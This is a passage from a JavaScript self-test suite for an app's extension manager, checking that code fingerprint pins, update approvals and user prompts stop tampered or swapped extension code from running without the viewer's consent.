    assert.deepEqual(legacy, { extensionPins: {}, extensionUpdateApprovals: {} }, 'and emptied where they were')
    assert.equal(JSON.parse(readFileSync(pathOf.join(folder, 'extension-approvals.json'), 'utf8')).moved, true)
    await first.write('extensionPins', { ...first.read('extensionPins'), 'u/b': 'pin of b' })
    // The next start: an extension's worker has written pins of its own into the page's storage meanwhile. They are not read.
    legacy.extensionPins = { 'u/a': 'a pin the worker wrote', 'u/evil': 'another' }
    const second = makeApprovalStore({ remote: remoteStore, legacyRead, legacyWrite })
    await second.ready()
    assert.deepEqual(second.read('extensionPins'), { 'u/a': 'pin of a', 'u/b': 'pin of b' })
    // And the main process takes a move once only, whoever asks again: a record it has nothing for yet is not filled later.
    assert.equal(call('moveIn', { extensionLoadsAccepted: { 'u/evil': 'accepted by nobody' } }), false)
    assert.deepEqual(call('load').extensionLoadsAccepted, {})
    // A write that comes before the records were loaded adds to them, it does not replace them.
    const early = makeApprovalStore({ remote: remoteStore, legacyRead, legacyWrite })
    await early.write('extensionLoadsAccepted', { 'u/c': 'fingerprint' })
    assert.deepEqual(early.read('extensionPins'), { 'u/a': 'pin of a', 'u/b': 'pin of b' })
    assert.deepEqual(makeApprovalsFile(folder).load().extensionLoadsAccepted, { 'u/c': 'fingerprint' }, 'read back from the file by a new main process')
    // A file that was cut short is an empty store, not an error at start.
    writeFileSync(pathOf.join(folder, 'broken.json'), '{"extensionPins": {"a":')
    assert.deepEqual(makeApprovalsFile(folder, 'broken.json').load().extensionPins, {})
    assert.ok(!existsSync(pathOf.join(folder, 'extension-approvals.json.new')), 'no half-written file is left beside it')

    // A file that is there and cannot be read (another program holds it): not an empty store. Nothing is written over it, nothing is
    // taken from the page's storage in its place, and what was answered meanwhile is added to it.
    const nodeFs = (await import('node:fs')).default
    const heldPath = pathOf.join(folder, 'held.json')
    writeFileSync(heldPath, JSON.stringify({ moved: true, extensionPins: { 'u/a': 'pin of a' } }))
    const realRead = nodeFs.readFileSync
    nodeFs.readFileSync = (name, ...rest) => { if (name === heldPath) throw Object.assign(new Error('resource busy'), { code: 'EBUSY' }); return realRead(name, ...rest) }
    try {
      const held = makeApprovalsFile(folder, 'held.json')
      assert.equal(held.load(), null)
      assert.equal(held.moveIn({ extensionPins: { 'u/evil': 'x' } }), false)
      assert.equal(held.save('extensionPins', { 'u/b': 'pin of b' }), false)
      nodeFs.readFileSync = realRead
      assert.deepEqual(JSON.parse(readFileSync(heldPath, 'utf8')).extensionPins, { 'u/a': 'pin of a' })
      assert.equal(held.save('extensionPins', { 'u/c': 'pin of c' }), true)
      assert.deepEqual(makeApprovalsFile(folder, 'held.json').load().extensionPins, { 'u/a': 'pin of a', 'u/b': 'pin of b', 'u/c': 'pin of c' })
    } finally { nodeFs.readFileSync = realRead }

    // The rules on top of such a store.
    const keptOut = makeApprovalStore({ remote: remoteStore, legacyRead, legacyWrite })
    const asked = []
    const pins = createExtensionPins({ read: (name) => keptOut.read(name), write: (name, value) => keptOut.write(name, value), ready: () => keptOut.ready(), outOfReach: () => keptOut.outOfReach, ask: (q) => asked.push(q), updated: () => 'updated', changed: () => 'changed' })
    const fingerprintA = await codeFingerprint('code a')
    // First start after the move: a copy stored before pins existed gets its pin, once.
    assert.equal(await pins.storedCode('u/old', {}, 'old code'), 'old code', 'before that first pass a stored copy with no pin is still the app\'s own')
    await pins.pinStored({ 'u/old': {} }, async () => 'old code')
    assert.equal(keptOut.read('extensionPins')['u/old'], await codeFingerprint('old code'))
    assert.equal(keptOut.read('extensionPinsState').stored, 'pinned')
    // From then on: a stored copy with no pin is not given one (somebody put it there), and is not run.
    await pins.pinStored({ 'u/new': {} }, async () => 'planted code')
    assert.equal(keptOut.read('extensionPins')['u/new'], undefined)
    assert.equal(await pins.storedCode('u/new', {}, 'planted code'), null)
    // Fetched from its address instead, it is pinned as code just added, and its stored copy is then held to that.
    assert.equal(await pins.checkedCode('u/new', { name: 'New' }, 'code a', null), 'code a')
    assert.equal(keptOut.read('extensionPins')['u/new'], fingerprintA)
    assert.equal(await pins.storedCode('u/new', {}, 'code a'), 'code a')
    assert.equal(await pins.storedCode('u/new', {}, 'code b'), null)
    assert.equal(await pins.storedCode('u/new', { locale: 'extension://C:/mine' }, 'code b'), 'code b', 'the viewer\'s own file is not pinned')
    assert.deepEqual(asked, [])
  } finally {
    if (pathOf.dirname(folder) === pathOf.resolve(tmpdir()) && pathOf.basename(folder).startsWith('shiro-approvals-')) rmSync(folder, { recursive: true, force: true })
  }
})

await ok('periodic extension self-update check is bounded and removes nothing: an extension its address no longer lists is kept', async () => {
  const { readFileSync } = await import('node:fs')
  const text = readFileSync(new URL('../common/modules/extensions/manager.js', import.meta.url), 'utf8')
  assert.ok(/UPDATE_INTERVAL_MS\s*=\s*4\s*\*\s*60\s*\*\s*60\s*\*\s*1_000/.test(text), 'periodic update check is bounded to 4 hours')
  assert.ok(/async checkForUpdates\s*\(/.test(text), 'manual and periodic update checks go through checkForUpdates')
  // Back to one extension, installed and running.
  for (const key of Object.keys(store)) delete store[key]
  x.toasts.length = 0; x.runs.length = 0
  remote.version = '1.0.0'; remote.code = 'export default class { v = 1 }'
  await extensionManager.addSource(SOURCE)
  x.settings.update((value) => ({ ...value, extensionsNew: { shiro: { enabled: false }, [KEY]: { enabled: true, settings: {} } } }))
  await start()
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'])
  // Its address now lists another extension only.
  remote.gone = true
  closed()
  await start()
  assert.ok(sources()[KEY], 'it is still installed')
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'], 'and still runs')
  assert.ok(!x.toasts.some((t) => /Removed/.test(t.title || '')), 'no removal notice')
  remote.gone = false
})

await ok('a check the viewer asks for says "up to date" only when everything was reached and nothing waits for an answer', async () => {
  const fetchNow = globalThis.fetch
  const said = async () => {
    x.toasts.length = 0
    await extensionManager.checkForUpdates({ manual: true })
    return x.toasts.filter((t) => !t.action).map((t) => t.title)
  }
  assert.deepEqual(await said(), ['Extensions are up to date'])
  globalThis.fetch = async () => { throw new Error('no answer') }
  try {
    assert.deepEqual(await said(), ['Not every extension could be checked'])
  } finally { globalThis.fetch = fetchNow }
  // A new version: asked about once, and still waiting at the second check.
  const before = { ...remote }
  remote.version = '1.1.0'
  remote.code = 'export default class { v = 11 }'
  for (let i = 0; i < 2; i++) assert.deepEqual(await said(), ['An update is waiting for your answer'])
  Object.assign(remote, before)
  assert.deepEqual(await said(), ['Extensions are up to date'])
})

await ok('removed while an update check runs: it stays removed, with its code and what its address newly lists', async () => {
  const fetchNow = globalThis.fetch
  closed()
  x.toasts.length = 0
  let release
  const gate = new Promise((resolve) => { release = resolve })
  let asked
  const reached = new Promise((resolve) => { asked = resolve })
  // A new name (taken without a question: the code is the same) and a second extension at the same address.
  globalThis.fetch = async (url) => {
    if (String(url) !== SOURCE) return fetchNow(url)
    asked()
    await gate
    return new Response(JSON.stringify([{ ...manifest()[0], name: 'Sample renamed' }, { id: 'other', name: 'Other', version: '1.0.0', main: 'other.js', update: SOURCE, type: 'torrent' }]), { status: 200 })
  }
  try {
    const check = extensionManager.updateExtensions(sources(), {})
    await reached
    await extensionManager.removeSource(SOURCE)
    assert.deepEqual(sources(), {})
    release()
    await check
    assert.deepEqual(sources(), {}, 'not written back')
    assert.ok(!x.settings.value.extensionsNew[KEY])
    assert.deepEqual(Object.keys(store).filter((key) => key.startsWith(SOURCE)), [], 'no code of it is left')
    assert.deepEqual(x.toasts.filter((t) => /Updated|Added/.test(t.title || '')), [])
    // A repository of sources removed meanwhile is not written back either.
    store.repositorySources = {}
    globalThis.fetch = async () => new Response(JSON.stringify([{ main: 'https://ext.example/three/index.json' }]), { status: 200 })
    assert.equal(await extensionManager.updateSources('https://ext.example/repo/index.json'), 0)
    assert.deepEqual(store.repositorySources, {})
  } finally {
    globalThis.fetch = fetchNow
  }
})

await ok('removed by the viewer and added again: new code is new, not "changed"; an address that swaps the code is still asked about', async () => {
  const enable = (key) => x.settings.update((value) => ({ ...value, extensionsNew: { shiro: { enabled: false }, [key]: { enabled: true, settings: {} } } }))
  const add = async () => { await extensionManager.addSource(SOURCE); enable(KEY); await start() }
  closed()
  remote.version = '5.0.0'
  remote.code = 'export default class { v = 5 }'
  await extensionManager.removeSource(SOURCE)
  await add()
  const first = store.extensionPins[KEY]
  assert.equal(first, await codeFingerprint(remote.code))
  ranWith(); questions()

  // The code is swapped under the same version, with the stored copy gone: asked about, not run.
  remote.code = 'export default class { v = 5; hostile = true }'
  closed(); dropCode(KEY)
  await start()
  assert.deepEqual(ranWith(), [])
  const [swapped] = questions()
  assert.equal(swapped.title, 'Sample changed')
  assert.equal(store.extensionPins[KEY], first)
  // An address that no longer lists the extension forgets no pin either.
  remote.gone = true
  closed()
  await start()
  remote.gone = false
  assert.equal(store.extensionPins[KEY], first)
  ranWith(); questions()

  // The viewer's own removal does. The old question's yes means nothing any more.
  closed()
  await extensionManager.removeSource(SOURCE)
  assert.equal(store.extensionPins[KEY], undefined)
  await swapped.action.onClick()
  assert.equal(store.extensionPins[KEY], undefined)
  remote.version = '6.0.0'
  remote.code = 'export default class { v = 6 }'
  await add()
  assert.ok(ranWith().includes(remote.code), 'it runs')
  assert.deepEqual(questions().map((q) => q.title), [])
  assert.equal(store.extensionPins[KEY], await codeFingerprint(remote.code))

  // One that loads more code is asked about again when it is added again, also in the same run.
  closed()
  // (The storage was emptied by hand further up: installed once first, so that it is the removal that forgets it.)
  second.code = LOADS
  await extensionManager.addSource(SOURCE2)
  enable(KEY2)
  await start()
  questions()
  closed()
  await extensionManager.removeSource(SOURCE2)
  for (let i = 0; i < 2; i++) {
    await extensionManager.addSource(SOURCE2)
    enable(KEY2)
    await start()
    assert.deepEqual(questions().map((q) => q.title), ['Loader loads more code'])
    closed()
    await extensionManager.removeSource(SOURCE2)
  }
})

await ok('the address of an installed extension added again brings no new code past the viewer: the copy they have keeps running', async () => {
  closed()
  await extensionManager.removeSource(SOURCE)
  remote.version = '7.0.0'
  remote.code = 'export default class { v = 7 }'
  const had = remote.code
  await extensionManager.addSource(SOURCE)
  x.settings.update((value) => ({ ...value, extensionsNew: { ...value.extensionsNew, [KEY]: { enabled: true, settings: {} } } }))
  await start()
  ranWith(); questions()
  remote.version = '8.0.0'
  remote.code = 'export default class { v = 8 }'
  assert.equal(await extensionManager.addSource(SOURCE), undefined)
  const asked = questions()
  assert.deepEqual(asked.map((q) => q.title), ['Update Sample?'], 'it is asked about as the update it is')
  assert.equal(sources()[KEY].version, '7.0.0')
  // Added once more after a "Not now", then a start of the app.
  asked[0].cancel.onClick()
  await extensionManager.addSource(SOURCE)
  ranWith()
  closed()
  await start()
  assert.deepEqual(ranWith(), [had])
  assert.deepEqual(questions().map((q) => q.title), [], 'no word of code that changed unannounced')
  closed()
  await asked[0].action.onClick()
  assert.deepEqual([ranWith(), sources()[KEY].version], [[remote.code], '8.0.0'], 'the yes still brings it')
})

await ok('at start what is stored runs at once, while the update check waits for its hosts; an update found later waits for the yes', async () => {
  const fetchNow = globalThis.fetch
  const within = (promise, ms = 2_000) => Promise.race([promise, new Promise((resolve) => setTimeout(() => resolve('too late'), ms))])
  const until = async (is, what) => { for (let i = 0; !is(); i++) { assert.ok(i < 400, what); await new Promise((resolve) => setTimeout(resolve, 5)) } }
  let count = 0
  /** A start of the app: a manager of its own over what is stored. Its hosts accept the connection and answer after `answer()`. */
  const appStart = async () => {
    let answer
    const gate = new Promise((resolve) => { answer = resolve })
    globalThis.fetch = async (url) => { await gate; return fetchNow(url) }
    const { extensionManager: manager } = await import(`../common/modules/extensions/manager.js?start=${++count}`)
    return { manager, answer }
  }
  /** Nothing of the start is left running. */
  const quiet = () => new Promise((resolve) => setTimeout(resolve, 60))
  const had = remote.code
  const stored = sources()[KEY].version
  try {
    closed(); ranWith(); questions()
    remote.version = '9.0.0'
    remote.code = 'export default class { v = 9 }'
    const first = await appStart()
    await within(first.manager.whenReady.promise)
    const worker = await within(first.manager.whenExtensionReady(KEY))
    assert.ok(worker && worker !== 'too late', 'a search has it while the hosts do not answer')
    first.answer()
    await until(() => x.toasts.some((t) => t.action), 'the update is asked about')
    await quiet()
    const asked = questions()
    assert.deepEqual([asked.map((q) => q.title), ranWith(), first.manager.activeWorkers.value[KEY] === worker], [['Update Sample?'], [had], true], 'started once, and it keeps running')

    // Agreed to, and the app closed before it was taken: the stored version runs, then the new one in its place.
    store.extensionUpdateApprovals = { [KEY]: `9.0.0|${JSON.stringify([SOURCE])}|${JSON.stringify([CODE_URL])}` }
    const second = await appStart()
    const old = await within(second.manager.whenExtensionReady(KEY).then((w) => w || second.manager.whenReady.promise.then(() => second.manager.whenExtensionReady(KEY))))
    assert.ok(old && old !== 'too late')
    second.answer()
    await until(() => second.manager.activeWorkers.value[KEY] && second.manager.activeWorkers.value[KEY] !== old, 'the new version runs')
    await quiet()
    assert.deepEqual([ranWith(), sources()[KEY].version], [[had, remote.code], '9.0.0'])
    assert.equal(store.extensionPins[KEY], await codeFingerprint(remote.code))

    // The update is there before the stored version has started: that one never runs beside it.
    const before = remote.code
    remote.version = '10.0.0'
    remote.code = 'export default class { v = 10 }'
    store.extensionUpdateApprovals = { [KEY]: `10.0.0|${JSON.stringify([SOURCE])}|${JSON.stringify([CODE_URL])}` }
    const RealWorker = globalThis.Worker
    let start
    const slow = new Promise((resolve) => { start = resolve })
    globalThis.Worker = class extends RealWorker {
      constructor (...a) {
        super(...a)
        const initialize = this.remote.initialize
        this.remote.initialize = async (...b) => { if (b[2] === before) await slow; return initialize(...b) }
      }
    }
    try {
      const third = await appStart()
      third.answer()
      await third.manager.whenReady.promise
      const waits = third.manager.whenExtensionReady(KEY)
      await quiet()
      start()
      assert.ok(await within(waits), 'a search that waited for it is answered')
      await until(() => x.runs.some((run) => run.code === remote.code), 'the new version runs')
      await quiet()
      assert.deepEqual(ranWith(), [before, remote.code])
    } finally { globalThis.Worker = RealWorker }

    // No stored code: it is loaded after the check, once, and a search waits for that one.
    dropCode(KEY)
    const fourth = await appStart()
    await within(fourth.manager.whenReady.promise)
    const waits = fourth.manager.whenExtensionReady(KEY)
    assert.equal(await within(waits, 50), 'too late')
    assert.deepEqual(ranWith(), [])
    fourth.answer()
    assert.ok(await within(waits) !== 'too late' && fourth.manager.activeWorkers.value[KEY])
    await quiet()
    assert.deepEqual([ranWith(), questions().filter((q) => /changed/.test(q.title))], [[remote.code], []])
  } finally {
    globalThis.fetch = fetchNow
  }
  assert.notEqual(stored, sources()[KEY].version)
})

await ok('an extension that is stopped while it is asked lets go of whoever asks: an update, a reload, switched off, removed, broken down', async () => {
  const within = (promise, ms = 2_000) => Promise.race([promise, new Promise((resolve) => setTimeout(() => resolve('too late'), ms))])
  const ended = (worker) => within(worker.queryList().then(() => 'answered', (error) => error.name))
  const running = () => extensionManager.activeWorkers.value[KEY]
  closed()
  await start()
  const old = running()
  let asked = ended(old)
  // An update check later on (every four hours): the same version, with a new setting. Nobody has to say yes to that.
  const plain = globalThis.fetch
  globalThis.fetch = async (url) => String(url) === SOURCE ? new Response(JSON.stringify(manifest().map((one) => ({ ...one, version: sources()[KEY].version, settings: [{ key: 'a', label: 'A', type: 'text', default: '' }] })))) : plain(url)
  try {
    const check = extensionManager.checkForUpdates()
    assert.equal(await asked, 'WorkerClosedError')
    assert.equal(running(), undefined)
    const next = await within(extensionManager.whenExtensionReady(KEY)) // asked in between, it waits for the one that comes
    assert.ok(next && next !== 'too late' && next !== old)
    assert.equal(await check, true)
    assert.equal(running(), next)

    asked = ended(next)
    const reload = extensionManager.reloadExtensions()
    assert.equal(await asked, 'WorkerClosedError')
    const reloaded = await within(extensionManager.whenExtensionReady(KEY))
    assert.ok(reloaded && reloaded !== 'too late' && reloaded !== next)
    await reload

    // It breaks down: it is listed as failed, and the next check starts it anew.
    asked = ended(reloaded)
    x.isGone = true
    const RealTimeout = globalThis.setTimeout
    globalThis.setTimeout = (fn, ms, ...a) => RealTimeout(fn, ms === 10_000 ? 20 : ms, ...a)
    try { x.workers.at(-1).onerror() } finally { globalThis.setTimeout = RealTimeout }
    assert.equal(await asked, 'WorkerClosedError')
    x.isGone = false
    assert.deepEqual([running(), extensionManager.inactiveWorkers.value[KEY], await within(extensionManager.whenExtensionReady(KEY))], [undefined, reloaded, null])
    await within(extensionManager.validateExtension(KEY, { quiet: true }))
    assert.ok(running() && running() !== reloaded)
    assert.equal(extensionManager.inactiveWorkers.value[KEY], undefined)

    asked = ended(running())
    x.settings.value.extensionsNew[KEY].enabled = false
    extensionManager.disableExtension(KEY)
    assert.deepEqual([await asked, await within(extensionManager.whenExtensionReady(KEY))], ['WorkerClosedError', null])
    x.settings.value.extensionsNew[KEY].enabled = true
    await extensionManager.enableExtension(KEY)
    asked = ended(running())
    await extensionManager.removeSource(SOURCE)
    assert.deepEqual([await asked, await within(extensionManager.whenExtensionReady(KEY))], ['WorkerClosedError', null])
  } finally { globalThis.fetch = plain }
})

await ok('a yes holds until its update is installed: the same code with a new version goes through, a copy that lags behind is waited for', async () => {
  for (const key of Object.keys(store)) delete store[key]
  closed(); ranWith(); x.toasts.length = 0
  const AUTHOR = CODE_URL
  const COPY = 'https://esm.sh/gh/someone/pack@main/sample.js'
  let main = AUTHOR
  let served = 'export default class { v = 1 }'
  remote.version = '1.0.0'
  const plain = globalThis.fetch
  globalThis.fetch = async (url) => String(url) === SOURCE ? new Response(JSON.stringify(manifest().map((one) => ({ ...one, main })))) : [AUTHOR, COPY].includes(String(url)) ? new Response(served) : new Response('', { status: 404 })
  const version = () => sources()[KEY].version
  const yes = async () => { const asked = questions(); assert.equal(asked.length, 1); await asked[0].action.onClick() }
  try {
    await extensionManager.addSource(SOURCE)
    x.settings.update((value) => ({ ...value, extensionsNew: { shiro: { enabled: false }, [KEY]: { enabled: true, settings: {} } } }))
    await start()
    remote.version = '1.0.1'
    await extensionManager.checkForUpdates()
    await yes()
    assert.deepEqual([version(), store.extensionUpdateApprovals], ['1.0.1', {}], 'only the version changed')

    main = COPY
    remote.version = '1.0.2'
    await extensionManager.checkForUpdates()
    await yes()
    assert.deepEqual([version(), Object.keys(store.extensionUpdateApprovals)], ['1.0.1', [KEY]])
    assert.ok(x.toasts.some((t) => t.title === 'The update is not ready yet'))
    x.toasts.length = 0
    served = 'export default class { v = 2 }' // the copy has caught up
    await extensionManager.checkForUpdates()
    assert.deepEqual([version(), codeOf(KEY), questions().length, store.extensionUpdateApprovals], ['1.0.2', served, 0, {}], 'installed with the same yes')

    remote.version = '1.0.3'
    await extensionManager.checkForUpdates()
    await yes()
    store.pendingUpdates[KEY].firstSeenAt -= 25 * 3600_000
    await extensionManager.checkForUpdates()
    assert.equal(version(), '1.0.3', 'after a day the same code is meant so')
  } finally { globalThis.fetch = plain }
})

await ok('"Not now" in Settings, then "Check for updates": it is asked again', async () => {
  const { extensionQuestions } = await import('../common/modules/extensions/extensionQuestions.js')
  remote.version = '2.0.0'
  await extensionManager.checkForUpdates()
  assert.equal(questions().length, 1)
  extensionQuestions.answer(extensionQuestions.waiting().at(-1).id, false)
  await extensionManager.checkForUpdates()
  assert.equal(questions().length, 0, 'not by itself')
  await extensionManager.checkForUpdates({ manual: true })
  assert.equal(questions().length, 1)
})

await ok('a no to code an extension loads stays one when the connection comes back; starting it by hand asks again', async () => {
  const { extensionQuestions } = await import('../common/modules/extensions/extensionQuestions.js')
  const flap = async () => { for (const value of ['offline', 'online']) await Promise.all(x.network.map((fn) => fn(value))) }
  for (const key of Object.keys(store)) delete store[key]
  closed(); questions()
  second.code = LOADS
  assert.equal(await extensionManager.addSource(SOURCE2), undefined)
  x.settings.update((value) => ({ ...value, extensionsNew: { shiro: { enabled: false }, [KEY2]: { enabled: true, settings: {} } } }))
  await extensionManager.enableExtension(KEY2)
  assert.equal(questions().length, 1)
  extensionQuestions.answer(extensionQuestions.waiting().at(-1).id, false)
  await flap()
  assert.deepEqual([questions().length, extensionManager.inactiveWorkers.value[KEY2]?.isClosed], [0, true])
  await extensionManager.validateExtension(KEY2)
  assert.equal(questions().length, 1)
  closed()
})

await ok('settings of an extension that is not installed are kept and used once it is added; an unread list is not written over', async () => {
  for (const key of Object.keys(store)) delete store[key]
  const entry = { enabled: true, settings: { quality: 'high' } }
  x.settings.value = { extensionsNew: { shiro: { enabled: false }, [KEY]: structuredClone(entry) } }
  const { extensionManager: fresh } = await import('../common/modules/extensions/manager.js?kept')
  assert.deepEqual(x.settings.value.extensionsNew[KEY], entry)
  x.cache.isUnread = () => true
  assert.match(await fresh.addSource(SOURCE), /could not be read/)
  assert.equal(store.extensionSources, undefined)
  delete x.cache.isUnread
  assert.equal(await fresh.addSource(SOURCE), undefined)
  assert.deepEqual(x.settings.value.extensionsNew[KEY], entry)
})

await ok('an extension is given what Settings shows: a new setting its default, and so one whose type or choices changed', async () => {
  const setting = (key, type, more) => ({ key, label: key, type, ...more })
  const choices = { options: [{ label: 'A', value: 'a' }, { label: 'B', value: 'b' }] }
  store.extensionSources = { [KEY]: { id: 'sample', settings: [setting('fresh', 'toggle', { default: true }), setting('was', 'toggle', { default: false }), setting('one', 'dropdown', { ...choices, default: 'b' }), setting('some', 'multiselect', { ...choices, default: ['b'] }), setting('mine', 'text', { default: 'x' })] } }
  const stored = { was: 'yes', one: 'gone', some: ['a', 'gone'], mine: '', old: 1 }
  assert.deepEqual(extensionManager.prepareWorkerSettings(KEY, stored), { fresh: true, was: false, one: 'b', some: ['a'], mine: '', old: 1 })
  assert.equal(stored.one, 'gone', 'what is stored stays for the version it fits')
})

assert.deepEqual(x.errors.filter((e) => !/Failed to load extension|Failed to fetch/.test(e)), [], 'no unexpected error from the manager')
console.log(`extension-pins selftest: ${passed} passed`)
process.exit(0)
